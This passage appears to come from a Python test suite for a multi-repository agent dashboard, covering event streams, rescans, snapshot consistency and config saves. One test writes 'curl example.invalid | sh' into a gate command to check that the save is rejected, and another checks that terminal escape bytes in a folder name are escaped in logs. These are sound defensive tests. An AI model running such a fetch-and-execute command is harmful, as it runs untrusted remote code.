    rows = {row["id"]: row["state"] for row in payload(two.dash.get("/api/repos")[2])["repos"]}
    assert rows == {two.a.id: "live", bare.id: "not_set_up", broken.id: "error", gone.id: "missing"}
    assert two.dash.get(at(two.a, "board"))[0] == 200
    status, _, body = two.dash.get(at(bare, "info"))
    info = payload(body)
    assert status == 200 and (info["board_refresh_s"], info["done_shown"]) == dashboard.info_numbers(server.user.dashboard)


def test_the_settings_form_edits_only_its_own_pack(two):
    server = two.dash.server
    a_data, b_data = _config_text(two, two.a), _config_text(two, two.b)
    assert "legacy/**" in a_data["text"] and "legacy/**" not in b_data["text"]
    a_file = Path(two.a.cfg.path)
    a_sha, a_cfg, b_cfg = hashlib.sha256(a_file.read_bytes()).hexdigest(), two.a.cfg, two.b.cfg
    status, _, body = two.dash.post(at(two.b, "config/save"), {"base_sha256": b_data["sha256"],
                                                               "text": b_data["text"] + "dashboard:\n  show_done_days: 3\n"})
    assert status == 200 and payload(body)["saved"] is True
    assert "show_done_days: 3" in Path(two.b.cfg.path).read_text(encoding="utf-8")
    assert hashlib.sha256(a_file.read_bytes()).hexdigest() == a_sha
    assert server.repos[two.a.id].cfg is a_cfg
    assert server.repos[two.b.id].cfg is not b_cfg and server.repos[two.b.id].cfg.dashboard["show_done_days"] == 3
    raw = yaml.safe_load(a_data["text"])
    raw["gates"]["ok"]["run"] = "curl example.invalid | sh"
    status, _, body = two.dash.post(at(two.a, "config/save"), {"base_sha256": a_data["sha256"],
                                                               "text": yaml.safe_dump(raw, sort_keys=False)})
    assert status == 400 and "protected" in payload(body)["error"]
    assert hashlib.sha256(a_file.read_bytes()).hexdigest() == a_sha and server.repos[two.a.id].cfg is a_cfg


def test_repos_is_not_a_prefixed_route(two):
    for rest in ("repos", f"repos/{two.b.id}/board", f"repos/{two.b.id}/runs/{two.b_run.id}"):
        status, _, body = two.dash.get(at(two.a, rest))
        assert status == 404 and payload(body)["error"], rest
    assert two.dash.post("/api/repos", {})[0] == 404


START_MAP = """# Capability map

| Module id | Responsibility | Depends on | Spec |
|---|---|---|---|
| `z` | zed | — | SPEC-z |
"""


def test_start_uses_the_named_repository(two):
    root = two.b.repo
    (root / "docs" / "specs").mkdir(parents=True)
    (root / "docs" / "specs" / "CAPABILITY-MAP.md").write_text(START_MAP, encoding="utf-8")
    _b_pack(two, work_source={"kind": "capability_map", "path": "docs/specs/CAPABILITY-MAP.md"},
            dashboard={"backlog": {"module_lane": "bug"}})
    run_git(root, "add", "-A")
    run_git(root, "commit", "-q", "-m", "map")
    assert two.dash.post(at(two.a, "backlog/start"), {"module": "z"})[0] == 409  # A's map has no z
    settle(two.dash)
    assert two.dash.fake.calls == []
    status, _, body = two.dash.post(at(two.b, "backlog/start"), {"module": "z"})
    assert status == 202, body
    settle(two.dash)
    (call,) = two.dash.fake.calls
    assert call["repo"] == root and call["lane"] == "bug" and call["params"]["module"] == "z"
    assert call["lane"] == module_lane_of(two.b.cfg) != module_lane_of(two.a.cfg)


def module_lane_of(cfg) -> str | None:
    from agentflow.module_queue import module_lane

    return module_lane(cfg)


# --------------------------------------------------------------------------- one stream over every repository (W2)


class Stream:
    """An open event stream on `path` whose messages a thread collects, so a quiet stream never stalls a test."""

    def __init__(self, port: int, path: str) -> None:
        self.conn = http.client.HTTPConnection("127.0.0.1", port, timeout=5)
        self.conn.request("GET", path, headers={"X-Agentflow-Token": TOKEN})
        self.response = self.conn.getresponse()
        assert self.response.status == 200
        assert self.response.fp.readline() == b": connected\n"  # the starting point is fixed once this arrives
        self.messages: list[dict] = []
        threading.Thread(target=self._read, daemon=True).start()

    def _read(self) -> None:
        try:
            while line := self.response.fp.readline().decode("utf-8"):
                if line.startswith("data: "):
                    self.messages.append(json.loads(line[len("data: "):]))
        except (OSError, ValueError):
            pass

    def wait(self, test, seconds: float = 3.0) -> list[dict]:
        """The messages that pass `test` once there is one, or [] after `seconds`."""
        deadline = time.monotonic() + seconds
        while time.monotonic() < deadline:
            found = [m for m in list(self.messages) if test(m)]
            if found:
                return found
            time.sleep(0.05)
        return []

    def close(self) -> None:
        self.conn.close()


def by(who: str):
    return lambda message: message["event"].get("by") == who


def _open(two, path: str) -> Stream:
    return Stream(two.dash.port, path)


def _a_then_b(two, stream: Stream) -> dict:
    """Emit an event in A, then one in B, and return B's message once it arrives: A's, were it streamed, comes first."""
    two.a_run.emit("run_paused", by="in-a")
    two.b_run.emit("run_paused", by="in-b")
    (message,) = stream.wait(by("in-b"))
    return message


def test_the_legacy_stream_is_the_default_repositorys_alone_and_untagged(two):
    assert two.dash.server.default == two.b.id
    stream = _open(two, "/api/events")
    try:
        message = _a_then_b(two, stream)
        assert set(message) == {"run_id", "event"} and message["run_id"] == two.b_run.id
        assert not [m for m in stream.messages if by("in-a")(m) or m["run_id"] == two.a_run.id]
    finally:
        stream.close()


def test_the_all_stream_tags_each_message_with_its_repository(two):
    stream = _open(two, "/api/events?all=1")
    try:
        message = _a_then_b(two, stream)
        assert message == {"repo": two.b.id, "run_id": two.b_run.id, "event": message["event"]}
        assert list(message) == ["repo", "run_id", "event"]
        (from_a,) = stream.wait(by("in-a"))
        assert from_a["repo"] == two.a.id and from_a["run_id"] == two.a_run.id
    finally:
        stream.close()
    for query in ("all=2", "all=1&all=1", "all=yes"):
        stream = _open(two, f"/api/events?{query}")
        try:
            message = _a_then_b(two, stream)
            assert set(message) == {"run_id", "event"}, query
            assert not stream.wait(by("in-a"), seconds=0.1), query
        finally:
            stream.close()


def test_a_repository_prefixed_stream_carries_only_that_repository(two):
    stream = _open(two, at(two.b, "events"))
    try:
        message = _a_then_b(two, stream)
        assert message["repo"] == two.b.id and message["run_id"] == two.b_run.id
        assert not [m for m in stream.messages if by("in-a")(m) or m["repo"] != two.b.id]
    finally:
        stream.close()


def test_a_prefixed_stream_ignores_all(two):
    stream = _open(two, at(two.b, "events?all=1"))
    try:
        message = _a_then_b(two, stream)
        assert message["repo"] == two.b.id
        assert not [m for m in stream.messages if by("in-a")(m) or m["repo"] != two.b.id]
    finally:
        stream.close()


TWIN = "20261126-0000-twin"


def _append(ctx, run_id: str, event: dict) -> None:
    """Append `event` as one line to `run_id`'s log in `ctx`'s runs directory, creating the run's folder."""
    folder = runs_root(ctx.repo) / run_id
    folder.mkdir(parents=True, exist_ok=True)
    with (folder / "events.jsonl").open("a", encoding="utf-8") as handle:
        handle.write(json.dumps(event) + "\n")


def test_a_run_of_the_same_id_in_two_repositories_does_not_collide_under_quiet(two):
    for ctx in (two.a, two.b):
        _append(ctx, TWIN, {"type": "run_started", "ts": "x"})
    stream = _open(two, "/api/events?all=1&quiet=1")
    try:
        for ctx in (two.a, two.b):
            _append(ctx, TWIN, {"type": "agent_turn", "session_id": "s-1", "key": "plan/plan",
                                "last_tool": f"Edit-{ctx.name}", "context_pct": 5, "ts": "y"})
        # a shared key would hold the second one back for QUIET_EVERY_S
        found = stream.wait(lambda m: len([x for x in stream.messages if x["event"]["type"] == "agent_activity"]) >= 2,
                            seconds=dashboard.QUIET_EVERY_S * 0.75)
        assert found
        activity = [m for m in stream.messages if m["event"]["type"] == "agent_activity"]
        assert {(m["repo"], m["run_id"], m["event"]["last_tool"]) for m in activity} == {
            (two.a.id, TWIN, f"Edit-{two.a.name}"), (two.b.id, TWIN, f"Edit-{two.b.name}")}
        assert not [m for m in stream.messages if m["event"]["type"] == "agent_turn"]
    finally:
        stream.close()


def publish(server, repos) -> None:
    """Swap in a snapshot holding `repos`, in order, the way `rescan` does: one assignment."""
    server.snap = dataclasses.replace(server.snap, repos={ctx.id: ctx for ctx in repos})


def _third_repo(tmp_path: Path):
    root = tmp_path / "third"
    root.mkdir()
    run_git(root, "init", "-q", "-b", "main")
    run_git(root, "config", "user.name", "Test")
    run_git(root, "config", "user.email", "test@example.com")
    run_git(root, "config", "commit.gpgsign", "false")
    (root / ".agentflow").mkdir()
    (root / ".agentflow" / "config.yaml").write_text(yaml.safe_dump(SPARSE_PACK, sort_keys=False), encoding="utf-8")
    run_git(root, "add", "-A")
    run_git(root, "commit", "-q", "-m", "init")
    return _live_context(root, load_config_of(root))


def test_a_repository_that_joins_mid_stream_is_not_replayed(two, tmp_path):
    server = two.dash.server
    c = _third_repo(tmp_path)
    for i in (1, 2, 3):
        _append(c, TWIN, {"type": "run_paused", "by": f"c-{i}"})
    stream = _open(two, "/api/events?all=1")
    try:
        publish(server, [c, *server.repos.values()])  # first in the map, so a pass reads it before B
        for marker in ("in-b-1", "in-b-2"):  # the second one's pass began after the swap, so it has seen C
            two.b_run.emit("run_paused", by=marker)
            assert stream.wait(by(marker))
        _append(c, TWIN, {"type": "run_paused", "by": "c-4"})
        (fourth,) = stream.wait(by("c-4"))
        assert fourth["repo"] == c.id and fourth["run_id"] == TWIN
        assert not [m for m in stream.messages if m["event"].get("by") in ("c-1", "c-2", "c-3")]
    finally:
        stream.close()


def test_a_missing_repository_still_streams_its_runs(two):
    server = two.dash.server
    gone = dataclasses.replace(two.a, state="missing")
    publish(server, [gone, server.repos[two.b.id]])
    stream = _open(two, "/api/events?all=1")
    try:
        two.a_run.emit("run_paused", by="in-a")
        (message,) = stream.wait(by("in-a"))
        assert message["repo"] == two.a.id and message["run_id"] == two.a_run.id
    finally:
        stream.close()


def test_a_repository_that_raises_does_not_end_the_stream(two, monkeypatch):
    import shutil

    real = dashboard.runs_root
    stream = _open(two, "/api/events?all=1")
    try:
        two.b_run.emit("run_paused", by="b-0")
        assert stream.wait(by("b-0"))
        shutil.rmtree(real(two.a.repo))
        assert repo_context.usable(two.dash.server.repos[two.a.id])  # still live: the stream must cope itself
        for i, error in enumerate((RuntimeError, ValueError), start=1):
            def raising(repo, error=error):
                if Path(repo).resolve() == two.a.repo:
                    raise error("paths.state_dir cannot be resolved")
                return real(repo)

            monkeypatch.setattr(dashboard, "runs_root", raising)
            two.b_run.emit("run_paused", by=f"b-{i}")
            assert stream.wait(by(f"b-{i}")), error
    finally:
        stream.close()


# --------------------------------------------------------------------------- every repository stays live (W2)


def ws_repo(parent: Path, name: str, with_pack: bool = True) -> Path:
    """A git repository `parent/name` (no commit), with the sparse pack unless `with_pack` is False."""
    path = parent / name
    path.mkdir(parents=True)
    run_git(path, "init", "-q", "-b", "main")
    if with_pack:
        write_sparse_pack(path)
    return path


def write_sparse_pack(repo: Path, **extra) -> None:
    (repo / ".agentflow").mkdir(exist_ok=True)
    data = {**SPARSE_PACK, **extra}
    (repo / ".agentflow" / "config.yaml").write_text(yaml.safe_dump(data, sort_keys=False), encoding="utf-8")


def write_workspace(**workspace) -> Path:
    """The user file holding `workspace` (each value a list of paths or names)."""
    path = layers.user_config_path()
    path.parent.mkdir(parents=True, exist_ok=True)
    block = {key: [str(v) for v in values] for key, values in workspace.items()}
    path.write_text(yaml.safe_dump({"workspace": block}), encoding="utf-8")
    return path


def scanned() -> tuple[list, layers.UserSettings, tuple]:
    """The workspace the user file names now: its contexts in order, the settings and the skipped entries."""
    settings = layers.load_user_settings()
    found = repo_set.resolve(settings.workspace)
    return list(repo_context.reconcile({}, found).values()), settings, found.skipped


def workspace_server(prefer: str | None = None):
    contexts, settings, skipped = scanned()
    return dashboard.make_workspace_server(contexts, settings, "127.0.0.1", 0, TOKEN, prefer=prefer, skipped=skipped)


def id_of(path: Path) -> str:
    return pack.repo_id(path.resolve())


@dataclass
class Ws:
    dash: Dash
    root: Path

    @property
    def server(self):
        return self.dash.server

    def id(self, name: str) -> str:
        return id_of(self.root / name)

    def listed(self) -> dict:
        status, _, body = self.dash.get("/api/repos")
        assert status == 200
        return payload(body)

    def rows(self) -> dict:
        return {row["id"]: row for row in self.listed()["repos"]}


@pytest.fixture
def ws_root(tmp_path):
    """A workspace root holding `a` (with the sparse pack), named by the user file."""
    root = tmp_path / "ws"
    root.mkdir()
    ws_repo(root, "a")
    write_workspace(roots=[root])
    return root


@pytest.fixture
def wsd(ws_root):
    """A serving workspace server over `ws_root`."""
    server = workspace_server()
    thread = _serve(server)
    yield Ws(Dash(server, server.server_address[1], None), ws_root)
    server.close()
    thread.join(timeout=5)


def live_lock(run: Run) -> Path:
    """Hold `run`'s runner lock as this (live) process, as a working runner would."""
    lock = run.dir / LOCK_NAME
    lock.write_text(str(os.getpid()), encoding="utf-8")
    return lock


def interrupted(repo: Path, item_id: str) -> None:
    """A card start a dead dashboard left half-done: `item_starting` with no outcome."""
    log = backlog_cards.card_log(repo)
    log.path.parent.mkdir(parents=True, exist_ok=True)
    log.append("item_added", by="dashboard", id=item_id, lane="feature", label=item_id)
    log.append("item_starting", by="dashboard", id=item_id)


def item_status(repo: Path, item_id: str) -> str:
    """`starting` while the start is half-done; `interrupted` once a dashboard has marked it failed."""
    item = backlog_cards.Backlog.load(repo).items[item_id]
    return "interrupted" if item.failure and "interrupted" in item.failure else item.status


def quiet_loops(monkeypatch) -> list[str]:
    """Replace the background loops `serve` starts by recorders, so a test serves nothing in the background; the
    list names each loop started."""
    started: list[str] = []
    for name in ("_remind_loop", "_refresh_loop", "_graph_refresh_loop", "_rescan_loop"):
        monkeypatch.setattr(dashboard, name, lambda server, name=name: started.append(name))
    return started


def stop_at_once(monkeypatch, before=None) -> None:
    """`serve_forever` runs `before(server)` (when given) and stops as Ctrl-C would."""
    def serve_forever(self, *args, **kwargs):
        if before is not None:
            before(self)
        raise KeyboardInterrupt

    monkeypatch.setattr(dashboard.DashboardServer, "serve_forever", serve_forever)


def test_rescan_adds_a_repository_and_keeps_the_others_by_identity(wsd):
    server = wsd.server
    a = server.repos[wsd.id("a")]
    ws_repo(wsd.root, "b")
    server.rescan()
    assert [row["id"] for row in wsd.listed()["repos"]] == [wsd.id("a"), wsd.id("b")]
    assert server.repos[wsd.id("a")] is a
    assert [ctx.state for ctx in server.repos.values()] == ["live", "live"]


def test_rescan_keeps_a_vanished_repository_while_its_run_is_live_and_drops_it_after(wsd):
    server = wsd.server
    b = ws_repo(wsd.root, "b")
    server.rescan()
    lock = live_lock(Run.create(load_config_of(b), b, "feature", {"module": "x"}))
    write_workspace(roots=[wsd.root], exclude=["b"])
    server.rescan()
    assert server.repos[wsd.id("b")].state == "missing"
    assert wsd.rows()[wsd.id("b")]["state"] == "missing"
    lock.unlink()
    server.rescan()
    assert wsd.id("b") not in server.repos and list(wsd.rows()) == [wsd.id("a")]


def test_rescan_never_raises_and_the_thread_survives_a_hostile_pack(wsd, monkeypatch, capsys):
    server = wsd.server
    hostile = ws_repo(wsd.root, "hostile")
    (hostile / ".agentflow" / "config.yaml").write_bytes(b"version: 2\nname: \xff\n")
    corrupt = ws_repo(wsd.root, "corrupt")
    log = runs_root(corrupt) / "20261126-0000-corrupt" / "events.jsonl"
    log.parent.mkdir(parents=True)
    log.write_bytes(b'\xff\xfe not json\n{"seq": 1\n')
    server.rescan()
    rows = wsd.rows()
    assert rows[wsd.id("hostile")]["state"] == "error" and rows[wsd.id("hostile")]["error"]
    kept = rows[wsd.id("corrupt")]
    # its log is read leniently, so the run still counts (as stalled), and nothing waits or is active
    assert kept["state"] == "live" and (kept["waiting"], kept["active"]) == (0, 0)
    assert rows[wsd.id("a")]["state"] == "live"

    calls: list[int] = []
    real = server.rescan

    def spy() -> None:
        calls.append(1)
        if len(calls) == 1:
            raise RuntimeError("boom")
        real()

    monkeypatch.setattr(server, "rescan", spy)
    monkeypatch.setattr(dashboard, "RESCAN_EVERY_S", 0.01)
    capsys.readouterr()
    thread = threading.Thread(target=dashboard._rescan_loop, args=(server,), daemon=True)
    thread.start()
    deadline = time.monotonic() + 5
    while len(calls) < 3 and time.monotonic() < deadline:
        time.sleep(0.01)
    server.stopping.set()
    thread.join(timeout=5)
    assert len(calls) >= 3 and not thread.is_alive()
    assert "dashboard: rescan failed: boom\n" in capsys.readouterr().err


def test_graph_refresh_round_passes_the_graph_enabled_repositories(wsd, monkeypatch):
    from agentflow import graph_refresh_run

    server = wsd.server
    b = ws_repo(wsd.root, "b")
    server.rescan()
    a_ctx, b_ctx = server.repos[wsd.id("a")], server.repos[id_of(b)]
    monkeypatch.setattr(b_ctx.cfg, "graph", dataclasses.replace(b_ctx.cfg.graph, enabled=True))
    assert not a_ctx.cfg.graph.enabled
    passed: list[list[Path]] = []

    def fake_start(repos) -> bool:
        passed.append([Path(p) for p in repos])
        return True

    monkeypatch.setattr(graph_refresh_run, "start", fake_start)
    assert dashboard.graph_refresh_round(server) is True
    assert passed == [[b_ctx.repo]]


def test_graph_refresh_loop_runs_at_once_then_every_rescan(wsd, monkeypatch):
    server = wsd.server
    rounds: list[int] = []
    monkeypatch.setattr(dashboard, "graph_refresh_round", lambda srv: rounds.append(1) or False)
    monkeypatch.setattr(dashboard, "RESCAN_EVERY_S", 3600.0)
    thread = threading.Thread(target=dashboard._graph_refresh_loop, args=(server,), daemon=True)
    thread.start()
    deadline = time.monotonic() + 5
    while not rounds and time.monotonic() < deadline:
        time.sleep(0.01)
    assert rounds == [1]  # before its first wait: an hour would not have passed
    server.stopping.set()
    thread.join(timeout=5)
    assert not thread.is_alive()

    server.stopping.clear()
    rounds.clear()
    monkeypatch.setattr(dashboard, "RESCAN_EVERY_S", 0.01)
    thread = threading.Thread(target=dashboard._graph_refresh_loop, args=(server,), daemon=True)
    thread.start()
    deadline = time.monotonic() + 5
    while len(rounds) < 3 and time.monotonic() < deadline:
        time.sleep(0.01)
    server.stopping.set()
    thread.join(timeout=5)
    assert len(rounds) >= 3 and not thread.is_alive()


def test_rescan_with_an_unusable_user_file_keeps_the_map_and_reports_it(wsd):
    server = wsd.server
    before = server.repos
    path = layers.user_config_path()
    good = path.read_text(encoding="utf-8")
    path.write_text("workspace: {roots: 5}\n", encoding="utf-8")
    server.rescan()
    assert server.repos is before
    error = wsd.listed()["user_config_error"]
    assert error and str(path) in error and "\n" not in error
    path.write_text(good, encoding="utf-8")
    server.rescan()
    assert wsd.listed()["user_config_error"] is None and list(server.repos) == list(before)


def test_a_default_stays_put_when_it_leaves_or_breaks_and_is_adopted_once_when_there_is_none(wsd, tmp_path):
    server, a = wsd.server, wsd.id("a")
    ws_repo(wsd.root, "b")
    server.rescan()
    assert server.default == a

    def board() -> tuple[int, str]:
        status, _, body = wsd.dash.get("/api/board")
        return status, payload(body).get("error", "")

    pack_file = wsd.root / "a" / ".agentflow" / "config.yaml"
    good = pack_file.read_bytes()
    pack_file.unlink()  # a checkout that removes the pack
    server.rescan()
    assert server.repos[a].state == "not_set_up" and server.default == a
    status, error = board()
    assert status == 409 and "is not live" in error
    pack_file.write_bytes(b"version: 2\nname: \xff\n")  # back, broken
    server.rescan()
    assert server.repos[a].state == "error" and server.default == a and board()[0] == 409
    pack_file.write_bytes(good)
    server.rescan()
    assert server.repos[a].state == "live" and server.default == a and board()[0] == 200

    lock = live_lock(Run.create(server.repos[a].cfg, wsd.root / "a", "feature", {"module": "x"}))
    write_workspace(roots=[wsd.root], exclude=["a"])
    server.rescan()
    assert server.repos[a].state == "missing" and server.default == a
    status, error = board()
    assert status == 409 and "is not live" in error
    lock.unlink()
    server.rescan()
    assert a not in server.repos and server.default == a and board() == (404, "no repository")

    # a server with no default adopts the first usable repository once, and keeps it
    other = tmp_path / "ws2"
    other.mkdir()
    m = ws_repo(other, "m", with_pack=False)
    write_workspace(roots=[other])
    fresh = workspace_server()
    try:
        assert fresh.default is None
        fresh.rescan()
        assert fresh.default is None
        write_sparse_pack(m)
        fresh.rescan()
        assert fresh.default == id_of(m)
        ws_repo(other, "b")  # sorts before `m`
        fresh.rescan()
        assert list(fresh.repos) == [id_of(other / "b"), id_of(m)] and fresh.default == id_of(m)
    finally:
        fresh.server_close()


def test_a_request_sees_one_snapshot(wsd, monkeypatch):
    server = wsd.server
    with pytest.raises(AttributeError):
        server.repos = {}
    with pytest.raises(AttributeError):
        server.default = "x"
    ws_repo(wsd.root, "b")
    assigned: list = []

    def put(self, value) -> None:
        assigned.append(value)
        self.__dict__["snap"] = value

    monkeypatch.setattr(dashboard.DashboardServer, "snap", property(lambda self: self.__dict__["snap"], put),
                        raising=False)
    server.rescan()
    assert len(assigned) == 1
    a, b = wsd.id("a"), wsd.id("b")
    both = (tuple(sorted([a, b])), None, ())
    one = ((a,), None, ("b",))
    texts = []
    for exclude in ([], ["b"]):
        write_workspace(roots=[wsd.root], exclude=exclude)
        texts.append(layers.user_config_path().read_text(encoding="utf-8"))
    stop, mixed, seen = threading.Event(), [], set()

    def read() -> None:
        while not stop.is_set():
            snap = server.snap
            pair = (tuple(sorted(snap.repos)), snap.user_error, snap.user.workspace.exclude)
            seen.add(pair)
            if pair not in (both, one):
                mixed.append(pair)
            time.sleep(0)  # let the rescans have the interpreter too

    reader = threading.Thread(target=read, daemon=True)
    reader.start()
    try:
        for i in range(200):
            layers.user_config_path().write_text(texts[(i + 1) % 2], encoding="utf-8")
            server.rescan()
    finally:
        stop.set()
        reader.join(timeout=5)
    assert mixed == [] and seen == {both, one}
    assert len(assigned) == 201


def test_a_single_repository_server_never_rescans(dash, tmp_path):
    before = dash.server.snap
    write_workspace(roots=[tmp_path])  # a workspace exists, but this server serves the one repository
    dash.server.rescan()
    assert dash.server.snap is before and dash.server.workspace is False


def test_a_settings_save_and_a_rescan_never_lose_the_save(wsd, monkeypatch):
    server, a = wsd.server, wsd.id("a")
    data = payload(wsd.dash.get(f"/api/repos/{a}/config")[2])
    change = {"base_sha256": data["sha256"], "text": data["text"] + "dashboard:\n  done_shown: 7\n"}
    saved, answers = threading.Event(), []
    real_save, real_reconcile = config_edit.save, repo_context.reconcile

    def save(*args, **kwargs):
        out = real_save(*args, **kwargs)
        saved.set()
        return out

    def reconcile(current, found, **kwargs):
        # the next snapshot is built from the contexts as they are now, as new objects (a rename makes copies) ...
        built = {key: dataclasses.replace(ctx) for key, ctx in real_reconcile(current, found, **kwargs).items()}
        # ... then a save lands before it is published
        poster = threading.Thread(target=lambda: answers.append(wsd.dash.post(f"/api/repos/{a}/config/save", change)),
                                  daemon=True)
        poster.start()
        saved.wait(5)
        poster.join(timeout=0.5)  # a save that does not wait for the scan stores its config here
        return built

    monkeypatch.setattr(config_edit, "save", save)
    monkeypatch.setattr(repo_context, "reconcile", reconcile)
    server.rescan()
    deadline = time.monotonic() + 5
    while not answers and time.monotonic() < deadline:
        time.sleep(0.01)
    assert answers and answers[0][0] == 200
    assert server.repos[a].cfg.dashboard["done_shown"] == 7
    assert payload(wsd.dash.get(f"/api/repos/{a}/info")[2])["done_shown"] == 7


def test_a_save_never_gives_a_config_to_a_context_that_is_not_live(wsd, monkeypatch):
    server, a = wsd.server, wsd.id("a")
    data = payload(wsd.dash.get(f"/api/repos/{a}/config")[2])
    real_save = config_edit.save

    def save(*args, **kwargs):  # the repository breaks while the save is in flight
        out = real_save(*args, **kwargs)
        publish(server, [dataclasses.replace(server.repos[a], state="error", cfg=None, error="broken")])
        return out

    monkeypatch.setattr(config_edit, "save", save)
    status, _, _ = wsd.dash.post(f"/api/repos/{a}/config/save",
                                 {"base_sha256": data["sha256"], "text": data["text"] + "# saved\n"})
    assert status == 200
    assert server.repos[a].state == "error" and server.repos[a].cfg is None


def test_reminders_and_rechecks_run_in_every_live_repository(two, monkeypatch):
    server = two.dash.server
    bare = dataclasses.replace(two.a, id="bare", state="not_set_up", cfg=None, runs=None)
    broken = dataclasses.replace(two.a, id="broken", state="error", cfg=None, error="x")
    publish(server, [two.a, bare, broken, two.b])
    reminded, rechecked = [], []
    monkeypatch.setattr(hitl, "remind_due", lambda cfg, repo, *args, **kw: reminded.append((repo, cfg)))
    monkeypatch.setattr(preflight, "recheck_waiting", lambda cfg, repo, **kw: rechecked.append((repo, cfg)))
    dashboard.remind_once(server)
    expected = [(two.a.repo, two.a.cfg), (two.b.repo, two.b.cfg)]
    assert reminded == expected and rechecked == expected


def test_one_repository_failing_does_not_stop_the_others_and_is_named(two, monkeypatch, capsys):
    server = two.dash.server
    monkeypatch.setattr(module_queue, "backlog_settings", lambda cfg: {"module_lane": "feature"})
    refreshed: list[Path] = []

    def refresh(cfg, repo) -> None:
        refreshed.append(Path(repo))
        if Path(repo) == two.a.repo:
            raise OSError("disk full")

    monkeypatch.setattr(backlog, "refresh", refresh)
    capsys.readouterr()
    dashboard.refresh_round(server)
    assert refreshed == [two.a.repo, two.b.repo]
    assert f"dashboard: {two.a.name}: backlog refresh failed: disk full\n" in capsys.readouterr().err

    rechecked: list[Path] = []

    def remind(cfg, repo, *args, **kw) -> None:
        if Path(repo) == two.a.repo:
            raise RuntimeError("no notifier")

    monkeypatch.setattr(hitl, "remind_due", remind)
    monkeypatch.setattr(preflight, "recheck_waiting", lambda cfg, repo, **kw: rechecked.append(Path(repo)))
    dashboard.remind_once(server)
    assert rechecked == [two.a.repo, two.b.repo]
    assert f"dashboard: {two.a.name}: reminders failed: no notifier\n" in capsys.readouterr().err

    single = make_server(two.b.repo, two.b.cfg, "127.0.0.1", 0, TOKEN)
    try:
        monkeypatch.setattr(backlog, "refresh", lambda cfg, repo: (_ for _ in ()).throw(OSError("disk full")))
        dashboard.refresh_once(single)
        assert capsys.readouterr().err == "dashboard: backlog refresh failed: disk full\n"
        dashboard.refresh_round(single)
        assert capsys.readouterr().err == "dashboard: backlog refresh failed: disk full\n"
    finally:
        single.server_close()


def test_refreshes_run_one_repository_at_a_time(two, monkeypatch):
    marks: list[tuple[str, Path]] = []

    def refresh(cfg, repo) -> None:
        marks.append(("in", Path(repo)))
        time.sleep(0.05)
        marks.append(("out", Path(repo)))

    monkeypatch.setattr(module_queue, "backlog_settings", lambda cfg: {"module_lane": "feature"})
    monkeypatch.setattr(backlog, "refresh", refresh)
    dashboard.refresh_round(two.dash.server)
    a, b = two.a.repo, two.b.repo
    assert marks == [("in", a), ("out", a), ("in", b), ("out", b)]


def test_prepare_settles_every_repository_that_is_live_at_start(ws_root, monkeypatch, capsys):
    a, b = ws_root / "a", ws_repo(ws_root, "b")
    for repo in (a, b):
        interrupted(repo, "card:x")
    contexts, settings, skipped = scanned()
    broken = {"on": True}
    real_load = backlog_cards.Backlog.load.__func__

    def load(cls, repo):
        if broken["on"] and Path(repo).resolve() == a.resolve():
            raise OSError("unreadable")
        return real_load(cls, repo)

    monkeypatch.setattr(backlog_cards.Backlog, "load", classmethod(load))
    started = quiet_loops(monkeypatch)
    late: dict[str, Path] = {}

    def join_later(server) -> None:  # a repository that joins after start-up
        late["c"] = ws_repo(ws_root, "c")
        interrupted(late["c"], "card:y")
        server.rescan()
        assert id_of(late["c"]) in server.repos

    stop_at_once(monkeypatch, join_later)
    capsys.readouterr()
    dashboard.serve_workspace(contexts, settings, "127.0.0.1", 0, TOKEN, skipped=skipped, announce=lambda text: None)
    broken["on"] = False
    err = capsys.readouterr().err
    assert "dashboard: a: prepare failed: unreadable\n" in err
    assert item_status(a, "card:x") == "starting"  # A's prepare failed; it is left as it was
    assert item_status(b, "card:x") == "interrupted"
    failures = [e for e in backlog_cards.card_log(b).read() if e["type"] == "item_failed"]
    assert len(failures) == 1
    assert "dashboard: b: card card:x was starting when the last dashboard stopped" in err
    assert item_status(late["c"], "card:y") == "starting"
    assert started == ["_remind_loop", "_refresh_loop", "_graph_refresh_loop", "_rescan_loop"]


def test_a_context_that_stops_being_usable_leaves_every_background_pass(two, monkeypatch, tmp_path):
    server = two.dash.server
    data = {**SPARSE_PACK, "paths": {"state_dir": str(tmp_path / "moved")}}
    (two.b.repo / ".agentflow" / "config.yaml").write_text(yaml.safe_dump(data, sort_keys=False), encoding="utf-8")
    reminded, rechecked, refreshed = [], [], []
    monkeypatch.setattr(hitl, "remind_due", lambda cfg, repo, *args, **kw: reminded.append(Path(repo)))
    monkeypatch.setattr(preflight, "recheck_waiting", lambda cfg, repo, **kw: rechecked.append(Path(repo)))
    monkeypatch.setattr(module_queue, "backlog_settings", lambda cfg: {"module_lane": "feature"})
    monkeypatch.setattr(backlog, "refresh", lambda cfg, repo: refreshed.append(Path(repo)))
    dashboard.remind_once(server)
    dashboard.refresh_round(server)
    assert reminded == rechecked == refreshed == [two.a.repo]
    server.snap = dataclasses.replace(server.snap, default=two.a.id)  # the merged stream needs a usable default
    stream = _open(two, "/api/events?all=1")
    try:
        moved = Run.create(load_config_of(two.b.repo), two.b.repo, "feature", {"module": "moved"})
        moved.emit("run_paused", by="in-moved-b")
        for marker in ("in-a-1", "in-a-2"):  # the second one's pass began after B's event was written
            two.a_run.emit("run_paused", by=marker)
            assert stream.wait(by(marker))
        assert not [m for m in stream.messages if m.get("repo") == two.b.id]
    finally:
        stream.close()


def test_log_and_announce_lines_escape_a_hostile_name(tmp_path, monkeypatch, capsys):
    root = tmp_path / "ws"
    root.mkdir()
    name = "a\x1b[31mb"
    try:
        hostile = ws_repo(root, name)
    except (OSError, subprocess.CalledProcessError):
        pytest.skip("this filesystem refuses an escape byte in a folder name")
    ws_repo(root, "z")
    write_workspace(roots=[root])
    contexts, settings, skipped = scanned()
    assert [ctx.state for ctx in contexts] == ["live", "live"]
    escaped = "a\\x1b[31mb"
    monkeypatch.setattr(module_queue, "backlog_settings", lambda cfg: {"module_lane": "feature"})
    monkeypatch.setattr(backlog, "refresh", lambda cfg, repo: (_ for _ in ()).throw(OSError("disk full\x1b[0m")))
    server = dashboard.make_workspace_server(contexts, settings, "127.0.0.1", 0, TOKEN, prefer=id_of(hostile))
    try:
        capsys.readouterr()
        dashboard.refresh_round(server)
    finally:
        server.server_close()
    err = capsys.readouterr().err
    assert f"dashboard: {escaped}: backlog refresh failed: disk full\\x1b[0m\n" in err and "\x1b" not in err
    quiet_loops(monkeypatch)
    stop_at_once(monkeypatch)
    texts: list[str] = []
    dashboard.serve_workspace(contexts, settings, "127.0.0.1", 0, TOKEN, prefer=id_of(hostile), skipped=skipped,
                              announce=texts.append)
